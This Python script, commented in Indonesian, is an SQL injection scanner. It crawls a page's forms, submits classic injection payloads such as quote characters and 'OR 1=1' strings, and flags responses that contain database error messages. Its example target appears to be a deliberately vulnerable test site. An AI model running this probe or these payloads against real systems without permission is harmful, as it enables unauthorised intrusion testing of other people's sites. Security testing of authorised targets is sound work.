
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse

def get_forms(url):
    """Mendapatkan semua form dari sebuah URL."""
    try:
        response = requests.get(url)
        soup = BeautifulSoup(response.content, 'html.parser')
        return soup.find_all('form')
    except requests.RequestException as e:
        print(f"Error fetching forms from {url}: {e}")
        return []

def submit_form(form, url, payload, settings):
    """Mengirimkan form dengan payload tertentu."""
    action = form.get('action')
    method = form.get('method', 'get').lower()
    
    # Membuat URL lengkap untuk action
    target_url = urljoin(url, action)
    
    inputs = form.find_all(['input', 'textarea', 'select'])
    data = {}
    for input_tag in inputs:
        name = input_tag.get('name')
        input_type = input_tag.get('type', 'text')
        
        if name:
            if input_type in ['text', 'textarea', 'password', 'email', 'search', 'tel', 'url']:
                data[name] = payload
            elif input_type == 'hidden':
                data[name] = input_tag.get('value', payload)
            elif input_type in ['radio', 'checkbox'] and input_tag.get('value'):
                if 'checked' in input_tag.attrs:
                    data[name] = input_tag.get('value')
            elif input_tag.name == 'select':
                # Coba payload pada opsi pertama jika ada
                option = input_tag.find('option')
                if option:
                    data[name] = payload
            else:
                # Untuk tipe input lain, coba kirim nilai default atau payload
                data[name] = input_tag.get('value', payload)

    try:
        if method == 'post':
            return requests.post(target_url, data=data, **settings)
        else:
            return requests.get(target_url, params=data, **settings)
    except requests.RequestException as e:
        print(f"Error submitting form to {target_url}: {e}")
        return None

def check(url, settings=None):
    """Memeriksa kerentanan SQL Injection pada URL yang diberikan."""
    if settings is None:
        settings = {} # Default settings jika tidak disediakan
    vulnerabilities = []
    sql_errors = [
        "you have an error in your sql syntax;",
        "warning: mysql_fetch_array()",
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated",
        "sql syntax error",
        "mysql_num_rows()",
        "microsoft ole db provider for odbc drivers error"
    ]
    
    payloads = ["'", '"', " OR 1=1 --", " OR 1=1#", " OR 1=1/*", "') OR '1'='1--", "') OR ('1'='1--"]
    
    forms = get_forms(url)
    if not forms:
        return vulnerabilities

    print(f"Found {len(forms)} forms on {url}.")

    for form in forms:
        for payload in payloads:
            response = submit_form(form, url, payload, settings)
            if response:
                content = response.text.lower()
                for error in sql_errors:
                    if error in content:
                        action_url = urljoin(url, form.get('action', ''))
                        message = {
                            'vulnerability': 'SQL Injection',
                            'affected_url': action_url,
                            'risk': 'Tinggi',
                            'details': f"Kerentanan ditemukan pada form (action='{form.get('action')}') dengan payload: {payload}",
                            'payload': payload
                        }
                        if message not in vulnerabilities:
                            vulnerabilities.append(message)
                        break # Lanjut ke payload berikutnya setelah menemukan error
    
    if vulnerabilities:
        print(f"Terdeteksi {len(vulnerabilities)} Potensi Kerentanan SQL Injection pada URL {url}.")
    else:
        print("Tidak ada potential SQL Injection yang terdeteksi.")
        
    return vulnerabilities

if __name__ == '__main__':
    # Contoh penggunaan
    test_url = 'http://testphp.vulnweb.com/artists.php?artist=1' # Ganti dengan URL yang ingin diuji
    results = check(test_url)
    if results:
        for res in results:
            print(res)
    else:
        print("No vulnerabilities found.")
